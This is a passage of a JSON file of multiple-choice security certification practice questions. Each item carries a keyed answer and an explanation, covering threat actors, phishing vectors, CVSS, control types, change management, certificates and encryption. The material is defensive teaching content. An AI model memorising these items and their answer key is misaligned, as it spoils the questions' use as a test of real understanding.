    "Key escrow assigned each account its own recovery key",
    "A unique salt was added to each password before hashing"
   ],
   "a": 3,
   "e": "A salt is random data added to each password before it is hashed, so identical passwords produce different hashes and precomputed rainbow tables stop working. Passwords are hashed rather than encrypted with public keys, because the system only needs to compare hashes, never to recover the original password.",
   "d": 1
  },
  {
   "id": 13,
   "t": "threat-intelligence",
   "x": "A security team subscribes to an automated service that delivers lists of known malicious IP addresses, domains, and file hashes, which its firewall and SIEM import several times a day. What is this service?",
   "o": [
    "A vulnerability scan",
    "A threat feed",
    "A penetration test",
    "A CVSS score"
   ],
   "a": 1,
   "e": "A threat feed is a continuously updated stream of indicators, such as malicious IP addresses, domains, and file hashes, that security tools can ingest automatically. A vulnerability scan looks for weaknesses in your own systems; it does not supply information about outside attackers.",
   "d": 2
  },
  {
   "id": 14,
   "t": "analyzing-vulnerabilities",
   "x": "A vulnerability report lists CVE-2026-1234 with a CVSS base score of 9.8. What does the 9.8 tell the security team?",
   "o": [
    "The probability that the flaw is exploited this year",
    "How many of the company's systems are affected by it",
    "The severity of the vulnerability on a 0 to 10 scale",
    "The year in which the flaw was first publicly reported"
   ],
   "a": 2,
   "e": "The Common Vulnerability Scoring System rates a vulnerability's severity from 0 to 10, based on factors such as how it can be exploited and what it affects; 9.8 is critical. Neither the CVE identifier nor the base score says how many of your own systems are affected; you learn that from your inventory and scans.",
   "d": 2
  },
  {
   "id": 15,
   "t": "analyzing-vulnerabilities",
   "x": "A team has time to fix one of two vulnerabilities this week, and both have the same CVSS base score. One is on an internet-facing web server with a public exploit available. The other is on an isolated lab server with no known exploit. Which should the team fix first?",
   "o": [
    "The lab server, because isolated systems receive fewer routine security checks",
    "The lab server, because a flaw with no known exploit could be an unpatched zero-day",
    "Either one, because the CVSS base score already reflects each system's exposure",
    "The web server, because exposure and a public exploit make an attack more likely"
   ],
   "a": 3,
   "e": "Prioritization weighs the likelihood of exploitation and the impact, not only the base score, and an exposed system with a working public exploit is far more likely to be attacked. The base score describes the flaw in general; it does not reflect how exposed each of your systems is.",
   "d": 2
  },
  {
   "id": 16,
   "t": "threat-actors",
   "x": "An attacker with little technical knowledge downloads a ready-made exploit kit and runs it against a list of websites, mainly to see what happens. Which threat actor and motivation best fit this attacker?",
   "o": [
    "Unskilled attacker motivated by curiosity",
    "State-sponsored actor motivated by espionage",
    "Organized crime motivated by financial gain",
    "Hacktivist motivated by ideology"
   ],
   "a": 0,
   "e": "An unskilled attacker relies on tools that others built and has few resources, and general curiosity is one of the motivations CompTIA lists. A hacktivist picks targets to advance a cause, and nothing here points to a cause or a deliberately chosen target.",
   "d": 2
  },
  {
   "id": 17,
   "t": "threat-actors",
   "x": "Shortly before leaving for a job at a competitor, an employee copies the company's customer list to a personal cloud storage account. Which threat actor carried out this act?",
   "o": [
    "Accidental threat actor",
    "Hacktivist",
    "Competitor",
    "Insider"
   ],
   "a": 3,
   "e": "An insider is someone with legitimate access who misuses it, as this employee did with data they were trusted to handle. The competitor may benefit from the list, but the employee took it, and the copy was deliberate, so this is not an accidental threat actor.",
   "d": 2
  },
  {
   "id": 18,
   "t": "advanced-persistent-threats",
   "x": "Investigators find that an attacker has had quiet access to a defense contractor's network for 14 months, moving slowly between systems and copying design documents a few at a time. Which term best describes this threat?",
   "o": [
    "Advanced persistent threat",
    "Unskilled attacker",
    "Watering hole attack",
    "Ransomware outbreak"
   ],
   "a": 0,
   "e": "An advanced persistent threat is a well-resourced attacker, often state-sponsored, that keeps long-term, hidden access to a target in order to steal information. Ransomware is loud by design, because it needs the victim to notice the attack and pay.",
   "d": 2
  },
  {
   "id": 19,
   "t": "message-threat-vectors",
   "x": "Employees receive text messages that appear to come from the IT help desk. Each message asks the employee to confirm their password on a linked page before their account is locked. Which threat vector category does this attack use?",
   "o": [
    "Image-based",
    "Attachment-based",
    "Message-based",
    "Network-based"
   ],
   "a": 2,
   "e": "Text messages are a message-based vector, and phishing sent this way is often called smishing. The attack relies only on the message text and a link; no image or attached file is involved.",
   "d": 2
  },
  {
   "id": 20,
   "t": "image-threat-vectors",
   "x": "Someone places stickers with QR codes over the official codes on a city's parking meters. Drivers who scan them reach a convincing payment page that collects their card details. Which threat vector does this attack use?",
   "o": [
    "Image-based",
    "Network-based",
    "Signal-based",
    "Attachment-based"
   ],
   "a": 0,
   "e": "QR codes are an image-based vector: the malicious link is hidden in an image that people cannot read before they scan it, an attack often called quishing. Signal-based vectors such as NFC and Bluetooth rely on radio communication, and scanning a printed code involves none.",
   "d": 2
  },
  {
   "id": 21,
   "t": "image-threat-vectors",
   "x": "A user visits a website that shows what looks like a CAPTCHA check. To prove they are human, the page tells them to press Windows+R, paste text it has already copied to the clipboard, and press Enter. What is the most likely purpose of this page?",
   "o": [
    "To capture the password the user types for the site",
    "To confirm that the visitor is not an automated bot",
    "To check that the browser accepts the site's cookies",
    "To get the user to run an attacker's command on their computer"
   ],
   "a": 3,
   "e": "Fake CAPTCHA pages borrow the look of a familiar check to persuade users to paste and run a command, which then installs malware with the user's own privileges. A real CAPTCHA never asks the user to run anything on their computer.",
   "d": 2
  },
  {
   "id": 22,
   "t": "attachment-threat-vectors",
   "x": "An accounts payable clerk receives an email with an invoice attached as a Word document. When opened, the document asks the clerk to select Enable Content to display the invoice correctly. What is the most likely risk?",
   "o": [
    "Embedded macros that run code once they are allowed",
    "A tracking image that reports when the file is opened",
    "Hidden text that changes the invoice's bank details",
    "A hidden link that leads to a fake sign-in page"
   ],
   "a": 0,
   "e": "Enable Content turns on macros, and attackers embed macros in documents so their code runs as soon as the user allows it, often to download malware. Microsoft Office blocks macros in files downloaded from the internet by default for this reason.",
   "d": 2
  },
  {
   "id": 23,
   "t": "security-controls",
   "x": "A company's data handling standard requires employees to save customer files only to an encrypted department share. Nothing on the workstations stops them from saving the files somewhere else. Which control type does this requirement represent?",
   "o": [
    "Directive",
    "Preventive",
    "Compensating",
    "Deterrent"
   ],
   "a": 0,
   "e": "A directive control tells people what they must do and depends on them following it, as this standard does. Preventive would fit only if a technical setting stopped employees from saving the files anywhere else, and nothing on these workstations does that.",
   "d": 1
  },
  {
   "id": 24,
   "t": "security-controls",
   "x": "Before the sign-in prompt appears, every company server displays a screen warning that all activity is monitored and that unauthorized users will be prosecuted. The screen itself blocks nothing and records nothing. Which control category and type best describe this screen?",
   "o": [
    "Physical, preventive",
    "Technical, deterrent",
    "Managerial, directive",
    "Operational, detective"
   ],
   "a": 1,
   "e": "The screen is a deterrent because it discourages intruders by making the consequences clear, and it is technical because the systems themselves display it. Managerial, directive would describe a written policy that tells employees what they must do, not a warning the servers show to discourage intruders.",
   "d": 1
  },
  {
   "id": 25,
   "t": "security-controls",
   "x": "A data center installs a clean-agent fire suppression system. When its sensors detect a fire, it releases the agent into the room to put the fire out and limit damage to the equipment. Which control category and type best describe the suppression system?",
   "o": [
    "Physical, corrective",
    "Managerial, compensating",
    "Operational, preventive",
    "Technical, detective"
   ],
   "a": 0,
   "e": "Fire suppression is a physical and environmental control, and it is corrective because it acts after a fire starts to stop it and limit the damage. The sensors do detect the fire, but the system exists to respond to it, and it is not a technical control, so Technical, detective does not describe it.",
   "d": 1
  },
  {
   "id": 26,
   "t": "security-controls",
   "x": "A network sensor has been configured to alert analysts whenever it sees traffic that matches known attack signatures. The team now reconfigures it to drop that traffic before it reaches the servers. How does this change the sensor's control type?",
   "o": [
    "From detective to preventive",
    "From deterrent to detective",
    "From preventive to corrective",
    "From directive to preventive"
   ],
   "a": 0,
   "e": "Raising an alert about an attack that is already under way is detective, and blocking the traffic so the attack never reaches its target is preventive. From preventive to corrective is wrong on both counts: the sensor was not blocking anything before the change, and corrective controls restore systems after an incident.",
   "d": 1
  },
  {
   "id": 27,
   "t": "the-cia-triad",
   "x": "A city water utility posts its daily water quality test results on a public website for anyone to read. Its security plan focuses on making sure no one can change the published values without authorization. Which security goal does this plan mainly address?",
   "o": [
    "Integrity",
    "Availability",
    "Confidentiality",
    "Non-repudiation"
   ],
   "a": 0,
   "e": "Integrity means data stays accurate and only authorized people can change it, which is what the utility needs for its published results. Confidentiality is not the goal here, because the results are public and anyone is meant to read them.",
   "d": 1
  },
  {
   "id": 28,
   "t": "authentication-authorization-and-accounting",
   "x": "An engineer's account exists and already has permission to use the build server. Her sign-in fails because the one-time code she enters from her authenticator app has expired. Which part of the AAA framework rejected her request?",
   "o": [
    "Attestation",
    "Authentication",
    "Authorization",
    "Accounting"
   ],
   "a": 1,
   "e": "Authentication proves that a user is who they claim to be, and the expired code means she did not complete that proof. Authorization decides what a user may reach only after authentication succeeds, and her permission to the build server was never the problem.",
   "d": 1
  },
  {
   "id": 29,
   "t": "non-repudiation",
   "x": "A software publisher lists a SHA-256 hash next to each download so customers can confirm the file arrived intact. An analyst points out that an attacker who replaced a file on the site could replace its hash as well. What should the publisher add to prove that each file came from the publisher?",
   "o": [
    "A digital signature made with the publisher's private key",
    "Encryption of each file with the publisher's public key",
    "A salt added to each file before it is hashed",
    "A SHA-512 hash in place of the SHA-256 hash"
   ],
   "a": 0,
   "e": "A digital signature is made with a private key that only the publisher holds, so a valid signature proves where the file came from as well as its integrity, which a hash alone cannot do. A SHA-512 hash in place of the SHA-256 hash is longer, but an attacker who controls the site can replace it as easily as the original.",
   "d": 1
  },
  {
   "id": 30,
   "t": "zero-trust",
   "x": "Help desk technicians sign in with domain administrator accounts for all of their work, including email and web browsing. If a technician opens a malicious attachment, the malware runs with full domain rights. Which change best addresses this risk?",
   "o": [
    "Give each technician a standard account for daily work and an admin account for admin tasks",
    "Add multifactor authentication to the domain administrator accounts",
    "Send all actions taken by domain administrators to a central log",
    "Require technicians to change their admin passwords every 30 days"
   ],
   "a": 0,
   "e": "Least privilege means working with the minimum rights a task needs, so email and browsing belong in a standard account and the admin account is used only for administrative work. Adding multifactor authentication to the domain administrator accounts makes them harder to steal, but malware opened by a signed-in technician still runs with full domain rights.",
   "d": 1
  },
  {
   "id": 31,
   "t": "change-management",
   "x": "A change request will move the company's VPN to a new provider. Before the change advisory board meets, the change manager asks the heads of sales, support, and finance, whose staff use the VPN every day, to review the timing and raise any concerns. Which part of the change process is the manager handling?",
   "o": [
    "Planning the backout",
    "Assigning ownership",
    "Involving stakeholders",
    "Reviewing test results"
   ],
   "a": 2,
   "e": "Stakeholders are the people and groups a change affects, and they should have a say before approval because the change may disrupt their work. Assigning ownership makes one person accountable for the change itself; it does not give the departments that depend on the VPN a voice in it.",
   "d": 1
  },
  {
   "id": 32,
   "t": "change-management",
   "x": "A change advisory board reviews a request to apply a vendor patch to the company's ERP system. The request names an owner and includes an impact analysis and a backout plan, but the patch has only been installed on the vendor's demonstration system. What should the board ask for before approving the change?",
   "o": [
    "Written approval from every user of the ERP system",
    "Results from testing the patch in an environment that mirrors production",
    "A shorter maintenance window so users are affected for less time",
    "A plan to fail forward instead of the backout plan"
   ],
   "a": 1,
   "e": "The board approves changes based on evidence that they will work, and test results from a sandbox that matches production show how the patch behaves on the company's own configuration. Written approval from every user of the ERP system is not part of the process; affected groups take part as stakeholders, and the board makes the decision.",
   "d": 1
  },
  {
   "id": 33,
   "t": "change-management",
   "x": "During an overnight maintenance window, a load balancer upgrade fails and the device stops passing traffic. The change plan says to reinstall the previous version and reload the saved configuration, but no one saved a copy of the configuration before the work began. Which part of the change was incomplete?",
   "o": [
    "The stakeholder review",
    "The maintenance window",
    "The impact analysis",
    "The backout plan"
   ],
   "a": 3,
   "e": "A backout plan has to include everything needed to return to the previous state, and a configuration backup taken before the change is part of that. The impact analysis estimates what the change could affect, and even a thorough one would not have produced a copy of the old configuration to reload.",
   "d": 1
  },
  {
   "id": 34,
   "t": "technical-change-management",
   "x": "A retailer's point-of-sale terminals run only executables whose file hashes appear on an application allow list. A change will update the payment application to a new version next week. What must the change plan include for the updated application to run?",
   "o": [
    "Restart each terminal before installing the update",
    "Add the new version's file hash to the allow list",
    "Turn off the allow list for the maintenance window",
    "Remove the old version's file hash from the deny list"
   ],
   "a": 1,
   "e": "An allow list permits only the applications on it, and a new version has a different file hash, so the terminals block it until the change adds that hash. Turning off the allow list for the maintenance window lowers security without solving anything, because the new version is blocked again as soon as the list is back on.",
   "d": 1
  },
  {
   "id": 35,
   "t": "technical-change-management",
   "x": "A technician is approved to replace a failed power supply in a core switch during tonight's maintenance window. On site, she sees that the switch firmware is two versions behind and wants to upgrade it too, since the switch will already be down. What should she do?",
   "o": [
    "Upgrade the firmware and add a note about it to the change record afterward",
    "Ask the network manager by phone and upgrade the firmware if the manager agrees",
    "Replace only the power supply and submit a separate request for the upgrade",
    "Upgrade the firmware, because it is a security improvement on the same switch"
   ],
   "a": 2,
   "e": "An approved change covers only the work it describes, and anything outside that scope is a restricted activity until it goes through its own review and approval. Upgrading the firmware and adding a note to the change record afterward still skips the impact analysis, testing, and backout planning that approval requires.",
   "d": 1
  },
  {
   "id": 36,
   "t": "technical-change-management",
   "x": "A billing application from a vendor that went out of business still runs on an old server. After every patch, its three services must be restarted in a specific order or billing fails, and only one senior administrator knows that order. What should the team do before the next change?",
   "o": [
    "Document the restart order in the server's operating procedures",
    "Remove the server from the patch schedule until it is replaced",
    "Restart the whole server in place of the individual services",
    "Make that administrator the owner of every change to the server"
   ],
   "a": 0,
   "e": "Legacy applications often depend on knowledge that few people hold, so the change process should record how they behave and keep the procedures up to date. Making that administrator the owner of every change to the server leaves the knowledge with one person, and the restart still fails whenever that person is unavailable.",
   "d": 1
  },
  {
   "id": 37,
   "t": "technical-change-management",
   "x": "For years, administrators have edited a web server's configuration files by hand. When a recent edit breaks the site, no one can tell which lines changed, who changed them, or what the earlier values were. Which practice would let the team compare earlier copies and restore the last working configuration?",
   "o": [
    "Impact analysis",
    "Version control",
    "Updating network diagrams",
    "A maintenance window"
   ],
   "a": 1,
   "e": "Version control keeps every revision of a file along with who made it and when, so the team can compare copies and roll back to a known good one. Updating network diagrams keeps documentation accurate after a change, but diagrams do not record the contents of configuration files.",
   "d": 1
  },
  {
   "id": 38,
   "t": "public-key-infrastructure",
   "x": "A company must encrypt about 40 TB of backup data every night before it is copied to an offsite facility, and the job has to finish within a few hours. Which approach best fits this requirement?",
   "o": [
    "Symmetric encryption with AES",
    "Asymmetric encryption with RSA",
    "Asymmetric encryption with ECC",
    "Diffie-Hellman key exchange"
   ],
   "a": 0,
   "e": "Symmetric algorithms such as AES are fast and suit bulk data, which is why they are used to encrypt large volumes such as nightly backups. Asymmetric encryption with RSA or ECC is far slower and is used for small items such as key exchange and digital signatures, not for terabytes of data.",
   "d": 1
  },
  {
   "id": 39,
   "t": "certificates",
   "x": "A company's customer portal uses a certificate issued by the company's internal certificate authority. Employees' managed laptops open the portal without warnings, but customers' browsers show a certificate error. What should the company do so customers can connect without warnings?",
   "o": [
    "Publish the internal authority's revocation list on the internet",
    "Get the portal's certificate from a third-party certificate authority",
    "Issue a wildcard certificate for the portal from the internal authority",
    "Replace the certificate with a self-signed certificate for the portal"
   ],
   "a": 1,
   "e": "Browsers and operating systems ship with the root certificates of public third-party CAs, so a certificate from one of them chains to a root of trust that customers' devices already have. The managed laptops trust the internal CA only because the company installed its root certificate on them, and a self-signed certificate would fail on customers' devices for the same reason.",
   "d": 1
  },
  {
   "id": 40,
   "t": "certificates",
   "x": "An administrator is requesting a TLS certificate for a new web server from a public certificate authority. She generates a key pair on the server and then creates a certificate signing request. What does the request send to the certificate authority?",
   "o": [
    "The private key, signed with the server's public key",
    "The private key and the server's identifying details",
    "Both keys, encrypted with the CA's public key",
    "The public key and the server's identifying details"
   ],
   "a": 3,
   "e": "A CSR carries the public key and identifying details such as the domain name, and the CA signs them to create the certificate. The private key never leaves the server, because anyone who held it could impersonate the site, so sending both keys to the CA, even encrypted, defeats the purpose of the key pair.",
   "d": 1
  },
  {
   "id": 41,
   "t": "certificates",
   "x": "A CA revokes a web server's certificate after the server's private key is stolen. A custom client application keeps connecting to the server without any warning, because it checks only that the certificate is within its validity dates and carries a valid CA signature. What is the client failing to do?",
   "o": [
    "Confirm that the certificate chains to a trusted root",
    "Compare the certificate's hash with the server's private key",
    "Check the certificate's status through a CRL or OCSP",
    "Verify that the certificate's key length meets policy"
   ],
   "a": 2,
   "e": "Revocation cancels a certificate before it expires, and a client learns about it only by checking a certificate revocation list or asking an OCSP responder. A revoked certificate still carries a valid CA signature and still chains to a trusted root, so confirming the chain does not catch the revocation.",
   "d": 1
  },
  {
   "id": 42,
   "t": "encrypting-data",
   "x": "Several lab technicians share one workstation that already uses full disk encryption. A researcher wants her research documents to stay unreadable to the other technicians while they are signed in to the same running system. Which type of encryption meets this need?",
   "o": [
    "File-level encryption",
    "Partition encryption",
    "Transport encryption",
    "Volume encryption"
   ],
   "a": 0,
   "e": "File-level encryption protects individual files with a key tied to the user, so they stay encrypted while the system is running and other people are signed in. Volume encryption, like full disk encryption, protects data when the device is off or stolen, but once the system starts and unlocks the volume, its contents are readable to anyone with file permissions.",
   "d": 1
  },
  {
   "id": 43,
   "t": "encrypting-data",
   "x": "A company's customer database uses database-level encryption, and its servers use full disk encryption. During a test, an analyst captures packets between the web application and the database server and reads customer names in the captured queries. What should the company add?",
   "o": [
    "Hashing of customer names before they are stored",
    "Full disk encryption on the web application server",
    "Encryption of the connection between the two servers",
    "A longer key for the database-level encryption"
   ],
   "a": 2,
   "e": "Database and full disk encryption protect data at rest, but these queries cross the network in cleartext, so the connection needs transport encryption such as TLS. A longer key for the database-level encryption makes stored data harder to attack, but it does nothing for queries that travel between the servers unencrypted.",
   "d": 1
  },
  {
   "id": 44,
   "t": "encrypting-data",
   "x": "An audit of a site-to-site VPN finds that it encrypts traffic with AES using 256-bit keys and authenticates the two peers with RSA using 1024-bit keys. Which setting should the auditor flag as weak?",
   "o": [
    "The 256-bit AES keys",
    "Both, since each key should use 4096 bits",
    "The 1024-bit RSA keys",
    "Neither, since both keys exceed 128 bits"
   ],
   "a": 2,
   "e": "Asymmetric algorithms such as RSA need much longer keys than symmetric ones for similar strength, and 1024-bit RSA is now too short, with 2048 bits the usual minimum. The 256-bit AES keys are strong; comparing them with the RSA key by bit count alone is misleading, because the two algorithms work in different ways.",
   "d": 1
  },
  {
   "id": 45,
   "t": "key-exchange",
   "x": "An administrator emails a partner an encrypted ZIP archive of contract drafts. The partner needs the password that decrypts the archive. How should the administrator deliver that password?",
   "o": [
    "Encrypted with the administrator's own private key",
    "In the subject line of the email that carries the file",
    "In a second email sent right after the first one",
    "By phone or another channel separate from the email"
   ],
   "a": 3,
   "e": "Sending the key through a separate channel is an out-of-band key exchange, so someone who intercepts the email does not also get the password. A second email sent right after the first one travels the same path, so anyone reading the first message can read the password too.",
   "d": 1
  },
  {
   "id": 46,
   "t": "hashing-and-digital-signatures",
   "x": "A purchasing clerk receives a digitally signed email asking her to change a supplier's bank details. Her email client reports that the signature is not valid. What does this result indicate?",
   "o": [
    "The message was encrypted with the wrong recipient's public key",
    "The message was changed or not signed with the sender's private key",
    "The clerk's private key has expired and must be renewed",
    "The message was read by someone else while it was in transit"
   ],
   "a": 1,
   "e": "Verification uses the sender's public key to check a hash that the sender's private key signed, so a failure means the content changed after signing or the claimed sender did not sign it. A signature provides integrity and proof of origin, not confidentiality, so it cannot reveal whether someone else read the message in transit.",
   "d": 1
  },
  {
   "id": 47,
   "t": "hashing-and-digital-signatures",
   "x": "A developer stores each user's random salt in the same database row as that user's password hash. A reviewer worries that an attacker who steals the table will also get every salt. How should the team respond to this concern?",
   "o": [
    "Salts need to be unique, not secret, so storing them with the hashes is normal",
    "Use one shared salt for all users so only a single value needs protecting",
    "Hash each salt with SHA-256 before storing it, so attackers cannot read it",
    "Salted hashes cannot be cracked, so where the salts are stored does not matter"
   ],
   "a": 0,
   "e": "A salt only has to be unique for each password: it makes identical passwords hash differently and makes precomputed tables useless, even when the attacker can read it. The claim that salted hashes cannot be cracked is wrong, because an attacker can still guess passwords one account at a time, which is why strong passwords still matter.",
   "d": 1
  },
  {
   "id": 48,
   "t": "obfuscation",
   "x": "An online store wants its order database to hold no card numbers at all, so a breach of that database exposes nothing an attacker could charge. The payment processor must still be able to charge returning customers' cards. Which technique meets both goals?",
   "o": [
    "Tokenization",
    "Hashing",
    "Symmetric encryption",
    "Data masking"
   ],
   "a": 0,
   "e": "Tokenization replaces each card number with a token that is useless outside the processor's system, and only the processor can map the token back to the real card for later charges. Hashing also keeps card numbers out of the database, but a hash cannot be turned back into a card number, so returning customers' cards could not be charged.",
   "d": 1
  },
  {
   "id": 49,
   "t": "threat-intelligence",
   "x": "A threat intelligence team finishes evaluating a new phishing campaign aimed at its industry. It then sends machine-readable indicators to the SOC's SIEM and a one-page summary of the business risk to executives. Which stage of the threat intelligence life cycle is the team performing?",
   "o": [
    "Collection",
    "Analysis",
    "Dissemination",
    "Processing"
   ],
   "a": 2,
   "e": "Dissemination delivers finished intelligence to the people and tools that need it, in a format each audience can use, such as indicators for the SIEM and a short risk summary for leaders. Analysis is the evaluation the team had already finished; it turns processed data into conclusions but does not deliver them.",
   "d": 2
  },
  {
   "id": 50,
   "t": "threat-intelligence",
   "x": "An analyst profiles a ransomware group by reading its posts on public social media, news coverage of its attacks, and reports that security vendors publish on their blogs. Anyone can read all of these sources for free. Which type of intelligence source is the analyst using?",
   "o": [
    "Dark web intelligence",
    "Information-sharing organization",
    "Open-source intelligence",
    "Proprietary threat intelligence"
   ],
   "a": 2,
   "e": "Open-source intelligence comes from publicly available material such as news, social media, and published research that anyone can read. Dark web intelligence comes from criminal forums and leak sites reached through anonymizing networks such as Tor, and this analyst used only public sources.",
   "d": 2
  },
  {
   "id": 51,
   "t": "threat-intelligence",
   "x": "Threat intelligence warns that a ransomware group is targeting hospitals in the region. A hospital's risk team notes that the attack would halt surgeries for days if it hit the scheduling system, but would cause only minor delays if it hit the cafeteria ordering system. Which factor is the team comparing between the two systems?",
   "o": [
    "Likelihood",
    "Threat actor capability",
    "Impact",
    "Exploitability"
   ],
   "a": 2,
   "e": "Impact is the harm a successful attack would cause, and the same ransomware would do far more damage to the scheduling system than to the cafeteria system. Likelihood is the chance that the attack happens at all, and the intelligence describes one threat facing both systems equally.",
   "d": 2
  },
  {
   "id": 52,
   "t": "analyzing-vulnerabilities",
   "x": "A scan finds two flaws in one application: a local privilege escalation that requires signing in at the server's console, and a remote code execution flaw that anyone can exploit across the network without an account. Why does the remote code execution flaw receive the higher CVSS base score?",
   "o": [
    "Fixing it requires a longer outage than fixing the other flaw would",
    "More of the company's servers run the version of the application that has it",
    "Its network attack vector and lack of required privileges make it easier to exploit",
    "Threat feeds report that attackers exploit it more often than the other flaw"
   ],
   "a": 2,
   "e": "The CVSS base score rates the flaw itself, and a flaw that can be reached over the network with no account is far easier to exploit than one that needs console access and a sign-in. Reports that attackers exploit it more often do not change the base score; CVSS tracks exploit activity in separate threat or temporal metrics, and teams weigh it during prioritization.",
   "d": 2
  },
  {
   "id": 53,
   "t": "analyzing-vulnerabilities",
   "x": "An advisory about a flaw in a VPN appliance gives one CVE identifier. The national vulnerability database entry for that identifier lists two base scores for the flaw, 7.5 and 8.7, with differently formatted vector strings. What is the most likely reason?",
   "o": [
    "The vendor partly fixed the flaw between the two assessments",
    "The flaw was scored under two different versions of CVSS",
    "Two different flaws in the appliance share one CVE identifier",
    "The higher score adds the environmental metrics of one customer"
   ],
   "a": 1,
   "e": "A CVE identifier names one specific vulnerability, and that flaw can be scored under more than one CVSS version, such as 3.1 and 4.0, each with its own metrics and vector string format. Two different flaws would not share one identifier, because each distinct vulnerability receives its own CVE entry.",
   "d": 2
  },
  {
   "id": 54,
   "t": "threat-actors",
   "x": "A ransomware operation recruits affiliates who break into victims' networks and split each ransom payment with the core team. The core team maintains the malware, runs a payment portal, and employs negotiators who bargain with victims. Which threat actor best fits this operation?",
   "o": [
    "Hacktivist",
    "Organized crime",
    "Competitor",
    "State-sponsored"
   ],
   "a": 1,
   "e": "Organized crime groups run attacks as a business, with specialized roles, shared profits, and a steady focus on financial gain, as this ransomware operation does. State-sponsored groups are also well resourced, but they serve a government's goals, such as espionage, rather than splitting ransom revenue with affiliates.",
   "d": 2
  },
  {
   "id": 55,
   "t": "threat-actors",
   "x": "An online retailer's website is knocked offline by a denial-of-service attack during the first hours of its biggest annual sale. No ransom demand or protest message follows, and investigators trace the payments for the attack to a company that sells the same products. Which threat actor is behind the attack?",
   "o": [
    "Unskilled attacker",
    "Organized crime",
    "Competitor",
    "Hacktivist"
   ],
   "a": 2,
   "e": "A competitor attacks to gain a business advantage, and taking a rival offline during its biggest sale pushes shoppers to other stores. Organized crime often uses denial of service for extortion, but that comes with a payment demand, and none was made here.",
   "d": 2
  },
  {
   "id": 56,
   "t": "threat-actors",
   "x": "While moving files to a new cloud storage service, a database administrator sets a folder of customer records to public access by mistake. An outside researcher finds the exposed folder and reports it. How should the security team classify the threat actor in this incident?",
   "o": [
    "External and unintentional",
    "External and malicious",
    "Internal and unintentional",
    "Internal and malicious"
   ],
   "a": 2,
   "e": "The administrator works for the company and exposed the data by accident, which makes them an internal, accidental threat actor. The researcher is outside the company, but finding and reporting the exposure did the company no harm, so the researcher is not the threat actor in this incident.",
   "d": 2
  },
  {
   "id": 57,
   "t": "threat-actors",
   "x": "Intruders in a trade ministry's network used exploits for two previously unknown vulnerabilities and custom malware that no security vendor had seen before. They ignored payment systems and copied only documents about upcoming trade negotiations. Which threat actor best fits this evidence?",
   "o": [
    "State-sponsored",
    "Hacktivist",
    "Organized crime",
    "Unskilled attacker"
   ],
   "a": 0,
   "e": "Unknown vulnerabilities and custom malware point to the large budget and high capability typical of state-sponsored actors, and taking only negotiation documents shows an espionage motive. Organized crime can also be well funded, but it seeks financial gain and would not pass over the payment systems.",
   "d": 2
  },
  {
   "id": 58,
   "t": "threat-actors",
   "x": "Over one weekend, an attacker defaces dozens of small business websites with the same banner showing the attacker's online handle, then posts screenshots of each defacement on a hacking forum. No demands, political messages, or stolen data are involved. Which motivation best explains these attacks?",
   "o": [
    "Notoriety",
    "Extortion",
    "Espionage",
    "Ideological"
   ],
   "a": 0,
   "e": "Signing every defacement with a handle and posting proof on a forum shows that the attacker wants recognition, which is the notoriety motivation. An ideological attacker, such as a hacktivist, uses a defacement to promote a cause, and these pages carry no message beyond the handle.",
   "d": 2
  },
  {
   "id": 59,
   "t": "threat-actors",
   "x": "A group known for violent attacks on government buildings breaks into a city's water treatment network and changes the chemical dosing settings. It then publishes a statement threatening more attacks on public utilities. Which threat actor best fits this group?",
   "o": [
    "Competitor",
    "Organized crime",
    "Terrorist",
    "Hacktivist"
   ],
   "a": 2,
   "e": "Terrorist actors use attacks that endanger the public to spread fear and chaos, and tampering with water treatment while threatening more attacks fits that pattern. A hacktivist promotes a cause through actions such as defacements, leaks, or denial of service, and usually avoids putting people in physical danger.",
   "d": 2
  },
  {
   "id": 60,
   "t": "advanced-persistent-threats",
   "x": "After an intrusion, a company resets every user password and reimages the laptop where the attack began. Two weeks later, the same attacker is back, signing in through a service account that no one remembers creating. What does this show about the attacker?",
   "o": [
    "They exploited the same unpatched flaw on the reimaged laptop",
    "They are an unskilled attacker repeating a public attack",
    "They set up more than one way back in to keep long-term access",
    "They guessed the new password of a regular user account"
   ],
   "a": 2,
   "e": "Advanced persistent threats expect to be discovered, so they create extra footholds such as hidden accounts and backdoors, and cleaning up the first entry point does not end their access. The attacker returned through an account created during the breach, not through the original flaw on the reimaged laptop.",
   "d": 2
  },
  {
   "id": 61,
   "t": "message-threat-vectors",
   "x": "A company's mobile carrier blocks SMS messages that contain known phishing links. Employees still receive phishing chats with a company logo and a link, delivered as RCS messages in their phones' default messaging app. Why does the carrier's filter miss them?",
   "o": [
    "RCS sends links inside images, so the filter cannot see the text",
    "RCS links are shortened automatically, so the filter cannot read them",
    "RCS messages arrive through Bluetooth from phones that are nearby",
    "RCS messages travel over data, often encrypted, outside SMS filtering"
   ],
   "a": 3,
   "e": "RCS is the richer successor to SMS, and its messages travel over the phone's data connection, often with end-to-end encryption, so filters built for the SMS channel never inspect them. RCS messages are not sent through Bluetooth from phones that are nearby; they arrive through the messaging service, so the attacker can be anywhere.",
   "d": 2
  },
  {
   "id": 62,
   "t": "message-threat-vectors",
   "x": "An employee receives a message in the company's collaboration platform from an outside account named IT Help Desk. The sender asks the employee to start a screen-sharing session so it can fix a mail problem. Which change would best reduce this risk?",
   "o": [
    "Require multifactor authentication for every employee sign-in",
    "Tag email from outside senders with an external warning banner",
    "Require remote employees to connect through the company VPN",
    "Limit external chat to an approved list of partner organizations"
   ],
   "a": 3,
   "e": "Many collaboration platforms accept messages from other organizations by default, and attackers use that to pose as internal support; allowing external chat only with approved partners removes this path. Requiring multifactor authentication for every employee sign-in protects employee accounts, but the attacker is using its own outside account and needs none of their credentials.",
   "d": 2
  },
  {
   "id": 63,
   "t": "message-threat-vectors",
   "x": "A phishing email shows the sender as Payroll Department, but the message came from a free webmail account. Employees who read it on their phones fall for it more often than those who read it on desktops. What most likely explains the difference?",
   "o": [
    "Many mobile mail apps show the display name and hide the sending address",
    "Mobile mail apps cannot scan attachments for malicious macros",
    "Email that reaches phones over cellular data skips the spam filter",
    "Phones download messages before the email gateway scans them"
   ],
   "a": 0,
   "e": "Mobile mail apps often show only the display name, which an attacker can set to anything, so the webmail address behind it stays hidden unless the user taps to see it. Spam filtering happens at the mail server or gateway before delivery, so email that reaches phones over cellular data does not skip it.",
   "d": 2
  },
  {
   "id": 64,
   "t": "image-threat-vectors",
   "x": "An email gateway lets image attachments through without inspecting their contents. An attacker sends an SVG file that opens in the user's browser and redirects to a fake sign-in page. Why can an SVG file do this when a JPEG cannot?",
   "o": [
    "SVG is XML text that can carry scripts a browser runs when it opens the file",
    "SVG images are always fetched from a remote server when displayed",
    "SVG files are compressed in a format that hides an executable inside",
